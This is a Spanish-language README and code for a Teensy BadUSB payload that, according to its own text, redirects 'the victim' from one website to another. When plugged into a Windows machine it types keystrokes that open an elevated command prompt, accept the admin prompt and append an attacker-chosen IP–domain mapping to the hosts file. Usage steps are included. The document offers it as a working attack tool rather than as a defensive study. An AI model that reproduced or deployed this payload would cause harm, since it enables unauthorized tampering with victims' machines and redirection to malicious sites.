##¿Qué hace?
1. Redirige a la víctima de un sitio a otro de nuestra elección.

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* Payload(s): [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).
1. Modificar la variable 'FROM' con el nombre del sitio desde donde será redirigido.
1. Modificar la variable 'TO' con la ip del sitio hacia donde será redirigido.

```
// Delay promedio en milisegundos
int ds = 750;

// Desde donde será redirigido
String FROM = "ejemplo.com";
// Hacia donde será redirigido
String TO = "127.0.0.1";

// Abrir cmd como Admin
GUI(R);
delay(ds);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*3);

// Modificar archivo hosts
Escribir("echo " + TO + " " + FROM + ">>%windir%\\System32\\drivers\\etc\\hosts");

// Salir
Escribir("exit");
```
